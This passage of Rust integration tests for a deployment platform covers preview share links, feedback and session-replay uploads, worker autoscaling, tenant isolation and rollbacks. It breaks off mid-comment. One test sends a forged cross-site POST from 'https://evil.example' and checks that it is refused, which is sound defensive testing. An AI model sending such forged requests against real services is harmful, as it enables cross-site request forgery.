    let d = settled(&w, s["id"].as_str().unwrap(), "production", s["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "failed", "NOT_SERVING never goes live: {d}");
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{}", svc["id"].as_str().unwrap()), Some(json!({"run": {"h2c": false}}))).await.0, StatusCode::BAD_REQUEST, "gRPC's health needs h2c");
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production", svc["id"].as_str().unwrap()), None).await;
    let h = host(&env["url"]);
    let req = Request::builder().uri("/").header("host", &h).header("te", "trailers").body(Body::empty()).unwrap();
    let v: Value = serde_json::from_slice(&w.public.clone().oneshot(req).await.unwrap().into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!((v["version"].as_str(), v["te"].as_str()), (Some("HTTP/2.0"), Some("trailers")), "{v}");
    let req = Request::builder().uri("/trailers").header("host", &h).body(Body::empty()).unwrap();
    let got = w.public.clone().oneshot(req).await.unwrap().into_body().collect().await.unwrap();
    assert_eq!(got.trailers().and_then(|t| t.get("grpc-status")).map(|v| v.to_str().unwrap()), Some("0"), "the status trailer reached the client");
    let (plain, _) = image_service(&w, "web", json!({"port": 80})).await;
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production", plain["id"].as_str().unwrap()), None).await;
    assert_eq!(visit(&w, &host(&env["url"]), "/").await.1["version"], "HTTP/1.1");
}

/// A roll previews share link on a preview roll apps serves: followed, its cookie set and on
/// without the token; asked of previews at every request (a revoked link stops at once); never
/// seen by the app; its guest gets the button posting from the page (not told where roll is),
/// and sees their link's notes only.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_previews_share_link_lets_its_guest_in_until_it_ends() {
    use apps_control::integrations::{Note, PreviewShares, Share};
    let w = world_with(|c| c.web_url = Some("https://roll.test".into())).await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(json!({"feedback": true}))).await.0, StatusCode::BAD_REQUEST, "previews only");
    let base = format!("/v1/apps/services/{id}/environments/pv-abc");
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"ephemeral": true, "access": {"token": "t".repeat(32)}, "feedback": true}))).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    let (_, d) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    settled(&w, &id, "pv-abc", d["id"].as_str().unwrap()).await;
    let (_, env) = call(&w.api, "GET", &base, None).await;
    let h = host(&env["url"]);
    // A visitor through the preview's own link: the button's notes go to the preview in roll,
    // and what's been said about a page comes from roll previews.
    let as_link = |path: &'static str| {
        let req = Request::builder().uri(path).header("host", &h).header("accept", "*/*").header("cookie", format!("roll_access_pv-abc={}", "t".repeat(32))).body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(req).await.unwrap();
            (resp.status(), String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    let (st, js) = as_link("/__roll/feedback.js").await;
    assert!(st == StatusCode::OK && js.contains("https://roll.test/app/projects/") && js.contains("previews?preview=abc"), "{st}");
    struct Said(Mutex<Vec<(String, String)>>);
    #[async_trait]
    impl apps_control::integrations::FeedbackNotes for Said {
        async fn notes(&self, _service: &str, env: &str, path: &str) -> anyhow::Result<Vec<Note>> {
            self.0.lock().push((env.into(), path.into()));
            Ok(vec![Note { path: path.into(), selector: "h1".into(), note: "bigger".into(), by: "ana".into(), at: 1 }])
        }
        fn keeps_recordings(&self) -> bool {
            false
        }
        async fn keep_recording(&self, _service: &str, _env: &str, _visitor: &str, _bytes: Vec<u8>) -> Result<Option<String>, (u16, String)> {
            Ok(None)
        }
    }
    let said = Arc::new(Said(Mutex::new(Vec::new())));
    w.apps.set_feedback_notes(said.clone());
    let (st, list) = as_link("/__roll/feedback.json?path=%2Fpricing").await;
    assert_eq!((st, serde_json::from_str::<Value>(&list).unwrap()[0]["note"].clone()), (StatusCode::OK, json!("bigger")));
    assert_eq!(*said.0.lock(), [("pv-abc".to_string(), "/pricing".to_string())], "the preview and the page's path");
    #[derive(Default)]
    struct Links {
        revoked: std::sync::atomic::AtomicBool,
        followed: Mutex<Vec<String>>,
        posted: Mutex<Vec<(String, String, String)>>,
    }
    #[async_trait]
    impl PreviewShares for Links {
        async fn live(&self, _service: &str, env: &str, token: &str, followed: bool) -> Option<Share> {
            if env != "pv-abc" || token != "share-1" || self.revoked.load(Ordering::SeqCst) {
                return None;
            }
            if followed {
                self.followed.lock().push(token.into());
            }
            Some(Share { ends_ms: i64::MAX / 2, notes: true })
        }
        async fn note(&self, _service: &str, env: &str, token: &str, body: &[u8]) -> Result<String, (u16, String)> {
            self.posted.lock().push((env.into(), token.into(), String::from_utf8_lossy(body).into()));
            Ok("rv_g".into())
        }
        async fn notes(&self, _service: &str, _env: &str, token: &str, path: &str) -> Vec<Note> {
            vec![Note { path: path.into(), selector: "h1".into(), note: format!("through {token}"), by: "guest:Ada".into(), at: 1 }]
        }
    }
    let links = Arc::new(Links::default());
    w.apps.set_preview_shares(links.clone());
    let send = |method: &'static str, path: &str, cookie: Option<&str>, origin: Option<String>, body: &'static str| {
        let mut r = Request::builder().method(method).uri(path).header("host", &h).header("accept", if path == "/page" { "text/html" } else { "*/*" });
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        if let Some(o) = origin {
            r = r.header("origin", o).header("content-type", "application/json");
        }
        w.public.clone().oneshot(r.body(Body::from(body)).unwrap())
    };
    let text = |r: axum::response::Response| async move { String::from_utf8(r.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap() };
    // Followed: its cookie for as long as it lasts, and on without the token.
    let r = send("GET", "/pricing?roll_share=share-1&plan=pro", None, None, "").await.unwrap();
    assert_eq!((r.status(), r.headers()["location"].to_str().unwrap()), (StatusCode::FOUND, "/pricing?plan=pro"));
    let set = r.headers()["set-cookie"].to_str().unwrap();
    assert!(set.starts_with("roll_share_pv-abc=share-1;") && set.contains("HttpOnly") && set.contains("Max-Age="), "{set}");
    assert_eq!(*links.followed.lock(), ["share-1"]);
    assert_eq!(send("GET", "/pricing?roll_share=nope", None, None, "").await.unwrap().status(), StatusCode::UNAUTHORIZED);
    // In with it, which the app never sees; the button posts from the page.
    let jar = Some("theme=dark; roll_share_pv-abc=share-1");
    let r = send("GET", "/pricing", jar, None, "").await.unwrap();
    assert_eq!(r.status(), StatusCode::OK);
    let app: Value = serde_json::from_str(&text(r).await).unwrap();
    assert_eq!(app["cookie"], "theme=dark", "the link is roll's: {app}");
    assert!(text(send("GET", "/page", jar, None, "").await.unwrap()).await.ends_with(r#"<script src="/__roll/feedback.js" defer></script></body></html>"#));
    let js = text(send("GET", "/__roll/feedback.js", jar, None, "").await.unwrap()).await;
    assert!(js.contains("const GUEST = true") && !js.contains("roll.test"), "a guest's button, not told where roll is");
    let list: Value = serde_json::from_str(&text(send("GET", "/__roll/feedback.json?path=%2Fpricing", jar, None, "").await.unwrap()).await).unwrap();
    assert_eq!(list[0]["note"], "through share-1", "their link's notes: {list}");
    let r = send("POST", "/__roll/notes", jar, Some(format!("http://{h}")), r#"{"name":"Ada","path":"/pricing","note":"Hi"}"#).await.unwrap();
    assert_eq!(r.status(), StatusCode::CREATED);
    assert_eq!(*links.posted.lock(), [("pv-abc".to_string(), "share-1".to_string(), r#"{"name":"Ada","path":"/pricing","note":"Hi"}"#.to_string())]);
    assert_eq!(send("POST", "/__roll/notes", jar, Some("https://evil.example".into()), "{}").await.unwrap().status(), StatusCode::FORBIDDEN, "from the preview's own pages only");
    // Revoked: out at the next request.
    links.revoked.store(true, Ordering::SeqCst);
    assert_eq!(send("GET", "/pricing", jar, None, "").await.unwrap().status(), StatusCode::UNAUTHORIZED);
}

/// A team visitor's note on a roll apps preview carries a session replay, as on previews' own
/// proxy: their button records, their upload goes to roll previews and its token comes back;
/// anyone else's upload is a 404 (a cookie by the link's name proves nothing), and one past
/// 2 MiB a 413, read no further.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_team_visitors_note_carries_a_session_replay() {
    use apps_control::integrations::{FeedbackNotes, Note};
    let w = world_with(|c| c.web_url = Some("https://roll.test".into())).await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let mut hosts = BTreeMap::new();
    for (env, access) in [("pv-team", json!({"token": "t".repeat(32)})), ("pv-open", Value::Null)] {
        let base = format!("/v1/apps/services/{id}/environments/{env}");
        let (st, e) = call(&w.api, "PUT", &base, Some(json!({"ephemeral": true, "access": access, "feedback": true}))).await;
        assert_eq!(st, StatusCode::OK, "{e}");
        let (_, d) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
        settled(&w, &id, env, d["id"].as_str().unwrap()).await;
        hosts.insert(env, host(&call(&w.api, "GET", &base, None).await.1["url"]));
    }
    struct Kept(Mutex<Vec<(String, String, usize)>>);
    #[async_trait]
    impl FeedbackNotes for Kept {
        async fn notes(&self, _service: &str, _env: &str, _path: &str) -> anyhow::Result<Vec<Note>> {
            Ok(Vec::new())
        }
        fn keeps_recordings(&self) -> bool {
            true
        }
        async fn keep_recording(&self, _service: &str, env: &str, visitor: &str, bytes: Vec<u8>) -> Result<Option<String>, (u16, String)> {
            self.0.lock().push((env.into(), visitor.into(), bytes.len()));
            Ok(Some("rrc_1".into()))
        }
    }
    let kept = Arc::new(Kept(Mutex::new(Vec::new())));
    w.apps.set_feedback_notes(kept.clone());
    let send = |env: &'static str, method: &'static str, path: &'static str, cookie: &str, body: Body| {
        let h = &hosts[env];
        let req = Request::builder().method(method).uri(path).header("host", h).header("origin", format!("http://{h}")).header("cookie", cookie).body(body).unwrap();
        w.public.clone().oneshot(req)
    };
    let text = |r: axum::response::Response| async move { String::from_utf8(r.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap() };
    let team = format!("roll_access_pv-team={}", "t".repeat(32));
    // The team's button records; nobody else's does.
    let js = text(send("pv-team", "GET", "/__roll/feedback.js", &team, Body::empty()).await.unwrap()).await;
    assert!(js.contains("roll previews' session recorder"), "the team's button records");
    let r = send("pv-team", "POST", "/__roll/recording", &team, Body::from(r#"{"events":[]}"#)).await.unwrap();
    assert_eq!(r.status(), StatusCode::CREATED);
    assert_eq!(serde_json::from_str::<Value>(&text(r).await).unwrap(), json!({"recording": "rrc_1"}));
    {
        let kept = kept.0.lock();
        assert!(kept.len() == 1 && kept[0].0 == "pv-team" && kept[0].1.starts_with("link:") && kept[0].2 == 13, "{kept:?}");
    }
    assert_eq!(send("pv-team", "GET", "/__roll/recording", &team, Body::empty()).await.unwrap().status(), StatusCode::NOT_FOUND, "nothing of one goes out");
    let anyone = "roll_access_pv-open=junk";
    assert!(text(send("pv-open", "GET", "/__roll/feedback.js", anyone, Body::empty()).await.unwrap()).await.contains("recorder = null(host, CANVAS, !!SESSIONS)"), "an outsider's button records nothing");
    assert_eq!(send("pv-open", "POST", "/__roll/recording", anyone, Body::from("{}")).await.unwrap().status(), StatusCode::NOT_FOUND, "nor uploads");
    // Past 2 MiB, in chunks with no length said: refused, nothing handed on.
    let chunks = futures::stream::iter((0..33).map(|_| Ok::<_, std::io::Error>(bytes::Bytes::from(vec![b' '; 64 << 10]))));
    assert_eq!(send("pv-team", "POST", "/__roll/recording", &team, Body::from_stream(chunks)).await.unwrap().status(), StatusCode::PAYLOAD_TOO_LARGE);
    assert_eq!(kept.0.lock().len(), 1);
    // Each browser the link lets in is its own visitor (the visit cookie its redeeming set), so
    // one person's uploads don't use up the team's replays.
    let mut seen = Vec::new();
    for _ in 0..2 {
        let r = send("pv-team", "GET", "/?roll_access=tttttttttttttttttttttttttttttttt", "", Body::empty()).await.unwrap();
        let visit = r.headers().get_all("set-cookie").iter().find_map(|c| c.to_str().ok()?.split(';').next()?.strip_prefix("roll_link_visit_pv-team=").map(str::to_string)).expect("a visit cookie");
        send("pv-team", "POST", "/__roll/recording", &format!("{team}; roll_link_visit_pv-team={visit}"), Body::from("{}")).await.unwrap();
        seen.push(kept.0.lock().last().unwrap().1.clone());
    }
    assert!(seen[0] != seen[1] && !seen.contains(&kept.0.lock()[0].1), "{seen:?}");
}

/// A worker that follows its work: its instances follow a stream group's lag within its bounds,
/// scaling in one at a time once fewer are wanted; streams by id, and only for a worker.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_worker_follows_its_streams_backlog() {
    let w = world_with(|c| c.live.scale_down_after = Duration::ZERO).await;
    let ws = w.apps.deps.workspace.clone().unwrap();
    ws.place(roll_workspace::Scope::All, &w.project, roll_workspace::Kind::Stream, "st_ag2345678abc", 0.0, 0.0).unwrap();
    let run = json!({"type": "worker", "min_instances": 1, "max_instances": 4, "scale": {"stream": "st_ag2345678abc", "group": "billing", "per_instance": 10}});
    let (svc, d) = image_service(&w, "billing", run).await;
    assert_eq!(d["status"], "active", "{d}");
    let id = svc["id"].as_str().unwrap().to_string();
    let live = w.apps.live(&id, "production");
    let up = |w: &World| w.fake.instances(&id).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    BACKLOG.store(35, Ordering::SeqCst);
    // The world's own reaper reads the backlog too: wait for the outcome, not one pass.
    for _ in 0..100 {
        w.apps.scale_workers().await;
        live.tick().await;
        if up(&w) == 4 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(up(&w), 4, "35 behind at 10 each: 4 (the ceiling)");
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["scaling"], json!({"backlog": 35, "wanted": 4}), "{env}");
    BACKLOG.store(0, Ordering::SeqCst);
    w.apps.scale_workers().await;
    live.tick().await;
    live.tick().await;
    // Its stop runs off the wake lock, the drain to finish its work.
    for _ in 0..200 {
        if up(&w) == 3 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(up(&w), 3, "caught up: one goes at a time");
    // A floor of 0 (KEDA's scale to zero): caught up, the last one goes; a backlog starts one.
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"min_instances": 0}}))).await;
    assert_eq!((st, &s["run"]["min_instances"]), (StatusCode::OK, &json!(0)), "{s}");
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    for (lag, want) in [(0, 0), (5, 1)] {
        BACKLOG.store(lag, Ordering::SeqCst);
        for _ in 0..200 {
            w.apps.scale_workers().await;
            live.tick().await;
            if up(&w) == want {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        assert_eq!(up(&w), want, "{lag} behind with a floor of 0");
    }
    BACKLOG.store(0, Ordering::SeqCst);
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"scale": {"stream": "orders", "group": "g"}}}))).await.0, StatusCode::BAD_REQUEST, "a stream by its id, never a name");
    // Becoming a web service drops it (a web service scales on its requests).
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"type": "web"}}))).await;
    assert_eq!((st, s["run"].get("scale")), (StatusCode::OK, None), "{s}");
    // Or a gauge of its own (KEDA's Prometheus scaler): the newest point of each series of the
    // last minute, the largest, one instance per `per_instance`.
    let (jobs, _) = image_service(&w, "jobs", json!({"type": "worker", "min_instances": 1, "max_instances": 5, "scale": {"metric": "queue.depth", "per_instance": 10}})).await;
    let jid = jobs["id"].as_str().unwrap().to_string();
    let jenv = format!("/v1/apps/services/{jid}/environments/production");
    call(&w.api, "PUT", &jenv, Some(json!({"traces": true}))).await;
    let token = w.apps.store.trace_token(&jid, "production").unwrap().unwrap();
    let now = code_sql::now_ms() as u64 * 1_000_000;
    let gauge = |v: u64, host: &str| json!({ "resourceMetrics": [{ "scopeMetrics": [{ "metrics": [{ "name": "queue.depth", "gauge": { "dataPoints": [{ "asInt": v.to_string(), "timeUnixNano": now.to_string(), "attributes": [{ "key": "host", "value": { "stringValue": host } }] }] } }] }] }] });
    for (v, from) in [(35, "a"), (20, "b")] {
        let req = Request::builder().method("POST").uri(format!("/_roll/otlp/{jid}/production/{token}/v1/metrics")).header("host", "x").header("content-type", "application/json").body(Body::from(gauge(v, from).to_string())).unwrap();
        assert_eq!(w.public.clone().oneshot(req).await.unwrap().status(), StatusCode::OK);
    }
    w.apps.scale_workers().await;
    let s = call(&w.api, "GET", &jenv, None).await.1["scaling"].clone();
    assert_eq!((s["backlog"].as_u64(), s["wanted"].as_u64()), (Some(35), Some(4)), "two series of it: the largest, 35, wants 4: {s}");
}

/// A worker follows a roll queue's depth as it follows a stream's lag: out while it fills, in
/// and down to zero once it's drained, and only for a queue on its own project's canvas (another
/// tenant's is never read).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_worker_follows_its_queues_depth() {
    let w = world_with(|c| c.live.scale_down_after = Duration::ZERO).await;
    let ws = w.apps.deps.workspace.clone().unwrap();
    ws.place(roll_workspace::Scope::All, &w.project, roll_workspace::Kind::Queue, "orders", 0.0, 0.0).unwrap();
    let run = json!({"type": "worker", "min_instances": 0, "max_instances": 4, "scale": {"vhost": "orders", "queue": "jobs", "per_instance": 10}});
    let (svc, d) = image_service(&w, "mailer", run).await;
    assert_eq!(d["status"], "active", "{d}");
    let id = svc["id"].as_str().unwrap().to_string();
    let live = w.apps.live(&id, "production");
    let up = |w: &World| w.fake.instances(&id).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    let settle = |depth: u64, want: usize| {
        let (w, live) = (&w, live.clone());
        async move {
            DEPTH.store(depth, Ordering::SeqCst);
            for _ in 0..300 {
                w.apps.scale_workers().await;
                live.tick().await;
                if up(w) == want {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            assert_eq!(up(w), want, "{depth} queued at 10 each");
        }
    };
    settle(25, 3).await;
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["scaling"], json!({"backlog": 25, "wanted": 3}), "{env}");
    // Drained: one at a time, down to none (a floor of 0).
    settle(0, 0).await;
    // Each run of steps one way is one event, the reason its backlog; the last run's is recorded
    // once it has stopped for `SCALE_RUN`.
    let mut ev = Value::Null;
    let deadline = Instant::now() + apps_control::live::SCALE_RUN + Duration::from_secs(25);
    while Instant::now() < deadline {
        ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
        let ours: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["service"] == id.as_str() && e["kind"].as_str().is_some_and(|k| k.starts_with("scale."))).collect();
        if ours.len() == 2 {
            assert_eq!((&ours[0]["kind"], &ours[0]["data"]["to"], &ours[1]["kind"], &ours[1]["data"]["to"]), (&json!("scale.out"), &json!(3), &json!("scale.in"), &json!(0)), "{ev}");
            ev = Value::Null;
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(ev.is_null(), "a scale.out and a scale.in: {ev}");
    // A queue on another project's canvas only: refused, never read.
    let other = ws.create("", "elsewhere", "", None).unwrap().id;
    ws.place(roll_workspace::Scope::All, &other, roll_workspace::Kind::Queue, "billing", 0.0, 0.0).unwrap();
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"scale": {"vhost": "billing", "queue": "jobs"}}}))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    DEPTH_READ.lock().clear();
    DEPTH.store(25, Ordering::SeqCst);
    // A background pass that began before the PATCH may still write the old queue's reading
    // once; the next pass clears it, so wait for that (bounded) rather than racing it.
    let mut env = Value::Null;
    for _ in 0..300 {
        w.apps.scale_workers().await;
        env = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1;
        if env["scaling"]["backlog"].is_null() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(!DEPTH_READ.lock().contains(&"billing".to_string()), "another project's queue isn't read");
    assert_eq!(env["scaling"]["backlog"], Value::Null, "{env}");
    let (_, logs) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs"), None).await;
    assert!(logs.to_string().contains("queue billing isn't on this service's project"), "{logs}");
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"scale": {"vhost": "orders", "queue": "jobs", "stream": "st_ag2345678abc"}}}))).await.0, StatusCode::BAD_REQUEST, "a queue or a stream, not both");
}

/// A worker follows a Sidekiq queue in its project's roll Redis (its list, and with `due` the
/// scheduled and retried jobs whose time has come): out with it and down to zero; a Redis that
/// can't be read leaves one instance after a minute of failed reads; another project's Redis is
/// never read.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_worker_follows_a_redis_queue() {
    let w = world_with(|c| c.live.scale_down_after = Duration::ZERO).await;
    let ws = w.apps.deps.workspace.clone().unwrap();
    ws.place(roll_workspace::Scope::All, &w.project, roll_workspace::Kind::Redis, "rd_jobs", 0.0, 0.0).unwrap();
    let run = json!({"type": "worker", "min_instances": 0, "max_instances": 4, "scale": {"redis": "rd_jobs", "sidekiq": "default", "due": true, "per_instance": 10}});
    let (svc, d) = image_service(&w, "sidekiq", run).await;
    assert_eq!(d["status"], "active", "{d}");
    let id = svc["id"].as_str().unwrap().to_string();
    let live = w.apps.live(&id, "production");
    let up = |w: &World| w.fake.instances(&id).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    let settle = |want: usize| {
        let (w, live) = (&w, live.clone());
        async move {
            for _ in 0..300 {
                w.apps.scale_workers().await;
                live.tick().await;
                if up(w) == want {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            assert_eq!(up(w), want, "{} queued at 10 each", REDIS_DEPTH.load(Ordering::SeqCst));
        }
    };
    // 23 queued and one due in each of schedule and retry: 25, three instances.
    REDIS_DEPTH.store(23, Ordering::SeqCst);
    settle(3).await;
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["scaling"], json!({"backlog": 25, "wanted": 3}), "{env}");
    assert!(["List(\"queue:default\")", "Due(\"schedule\")", "Due(\"retry\")"].iter().all(|k| REDIS_READ.lock().contains(&format!("rd_jobs {k}"))), "{:?}", REDIS_READ.lock());
    // The Redis stops answering: what it wanted stays a while, then one instance runs. The
    // reaper's own pass (every ten seconds) reads it too, so count the reads that failed, not
    // the passes made here: while fewer than FAILED_READS have (counted after `up`), three run.
    let failed_reads = apps_control::scale::FAILED_READS;
    REDIS_FAILED.store(0, Ordering::SeqCst);
    REDIS_DOWN.store(true, Ordering::SeqCst);
    let mut kept = 0;
    for _ in 0..300 {
        w.apps.scale_workers().await;
        live.tick().await;
        let n = up(&w);
        let failed = REDIS_FAILED.load(Ordering::SeqCst);
        if failed < failed_reads {
            assert_eq!(n, 3, "{failed} failed reads keep what it wanted");
            kept = failed;
        }
        if failed >= failed_reads - 1 {
            break;
        }
    }
    assert!(kept > 0, "a failed read kept what it wanted");
    settle(1).await;
    // Answering again and drained: down to none.
    REDIS_DOWN.store(false, Ordering::SeqCst);
    REDIS_DEPTH.store(0, Ordering::SeqCst);
    let run = json!({"run": {"scale": {"redis": "rd_jobs", "sidekiq": "default", "per_instance": 10}}});
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(run)).await.0, StatusCode::OK);
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    settle(0).await;
    // A Redis on another project's canvas only: never read.
    let other = ws.create("", "elsewhere", "", None).unwrap().id;
    ws.place(roll_workspace::Scope::All, &other, roll_workspace::Kind::Redis, "rd_theirs", 0.0, 0.0).unwrap();
    let theirs = json!({"run": {"scale": {"redis": "rd_theirs", "list": "jobs"}}});
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(theirs)).await.0, StatusCode::OK);
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    for _ in 0..3 {
        w.apps.scale_workers().await;
    }
    assert!(!REDIS_READ.lock().iter().any(|r| r.starts_with("rd_theirs")), "another project's Redis isn't read");
    let (_, logs) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs"), None).await;
    assert!(logs.to_string().contains("redis rd_theirs isn't on this service's project"), "{logs}");
    for bad in [json!({"redis": "rd_jobs"}), json!({"redis": "rd_jobs", "list": "a", "celery": "b"}), json!({"redis": "rd_jobs", "list": "a", "due": true}), json!({"redis": "rd_jobs", "bullmq": "q", "vhost": "orders", "queue": "jobs"})] {
        assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"scale": bad.clone()}}))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
}

/// A rollback brings back the variables of the deployment it returns to (in the activity), or
/// keeps today's when asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_rollback_restores_its_deployments_variables() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "api", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80}, "variables": {"MODE": "old"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d1 = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"volume": {"mount": "/data", "size_gb": 1}}}))).await;
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"MODE": "broken", "EXTRA": "1", "TOKEN": "t"}, "seal": ["TOKEN"]}))).await;
    let (_, d2) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    let vals = |w: &World| {
        let (api, base) = (w.api.clone(), base.clone());
        async move { call(&api, "GET", &format!("{base}/variables/values"), None).await.1 }
    };
    // "Roll back" with no deployment: the one before; then nothing before d1, never forward to d2.
    // Asked from what was seen live (`from`: a crash loop's card in chat), it walks back once:
    // not from a deployment that isn't live, and not again while the rollback is on its way or
    // after it went live.
    assert_eq!(call(&w.api, "POST", &format!("{base}/rollback"), Some(json!({"from": d1["id"]}))).await.0, StatusCode::CONFLICT, "d1 isn't what's live");
    let (st, r) = call(&w.api, "POST", &format!("{base}/rollback"), Some(json!({"from": d2["id"]}))).await;
    assert_eq!((st, &r["rollback_of"]), (StatusCode::ACCEPTED, &d1["id"]), "{r}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/rollback"), Some(json!({"from": d2["id"]}))).await.0, StatusCode::CONFLICT, "asked twice, once");
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    assert_eq!(call(&w.api, "POST", &format!("{base}/rollback"), Some(json!({"from": d2["id"]}))).await.0, StatusCode::CONFLICT, "d2 isn't live any more");
    assert_eq!(call(&w.api, "POST", &format!("{base}/rollback"), None).await.0, StatusCode::CONFLICT);
    // The volume is the service's as it is now: rolled back past its addition, still mounted.
    let row = w.apps.store.deployment(r["id"].as_str().unwrap()).unwrap();
    assert_eq!(row.run.volume.as_ref().map(|v| v.mount.as_str()), Some("/data"), "the volume stays mounted");
    let v = vals(&w).await;
    assert_eq!((v["MODE"].as_str(), v.get("EXTRA")), (Some("old"), None), "{v}");
    let (_, act) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(act.as_array().unwrap().iter().any(|e| e["kind"] == "audit.variables.restored"), "{act}");
    let (_, r) = call(&w.api, "POST", &format!("{base}/deploys/{}/rollback", d2["id"].as_str().unwrap()), Some(json!({"keep_variables": true}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    assert_eq!(vals(&w).await["MODE"], "old", "kept");
    // What a rollback brings back sealed comes back sealed.
    let (_, r) = call(&w.api, "POST", &format!("{base}/deploys/{}/rollback", d2["id"].as_str().unwrap()), None).await;
    settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    let v = vals(&w).await;
    assert_eq!((v["MODE"].as_str(), v.get("TOKEN")), (Some("broken"), None), "{v}");
    let (_, listed) = call(&w.api, "GET", &format!("{base}/variables"), None).await;
    assert!(listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == "TOKEN" && x["sealed"] == true), "{listed}");
}

fn lsn_timeline(kind: apps_control::model::LinkKind) -> Option<u32> {
    (kind == apps_control::model::LinkKind::Postgres).then_some(1)
}

/// The data rolled back with the code: each deployment records where its linked Postgres and
/// Redis were before its pre-deploy; a rollback with its data to the one before lists them (dry
/// run), is refused before anything changes when the caller lacks the right on one or another
/// service uses one too, and otherwise stops what writes (maintenance, paused, schedules off; deploys and a resume refused
/// meanwhile), rewinds each database as the caller, rolls the image back and starts again what
/// it stopped, each step in the audit log. rolld dying midway through a rewind, the next process
